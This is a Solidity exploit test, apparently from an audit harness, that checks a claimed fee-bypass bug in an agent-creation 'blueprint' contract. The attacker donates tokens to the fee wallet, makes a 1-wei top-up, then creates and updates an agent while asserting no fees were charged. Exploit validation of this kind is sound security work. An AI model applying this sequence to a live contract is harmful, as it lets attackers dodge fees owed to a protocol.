// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9119_L07b1b2_r3 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address worker = makeAddr("worker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(attacker, 1000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        _attacker(attacker);
        _victim(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Step 2 (alternative): donate tokens directly to feeCollectionWalletAddress
        mockToken.transfer(feeWallet, 500e18);

        // Step 3: minimal top-up, allegedly credited off the inflated fee wallet balance
        blueprint.userTopUp(address(mockToken), 1);

        uint256 balBefore = mockToken.balanceOf(attacker);

        // Step 4: create agent, allegedly free due to inflated credit
        blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "https://server", address(mockToken)
        );
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        vm.stopPrank();

        // A worker picks up the request (normal operation) so update path is reachable
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, reqId);

        // Attacker attempts the update path with the same "credit"
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), projectId, reqId, "cfg");

        uint256 balAfter = mockToken.balanceOf(attacker);

        // Claimed harmful outcome: attacker pays nothing (both fees bypassed)
        assertEq(balAfter, balBefore, "attacker still charged full fees -> no bypass");
    }
}

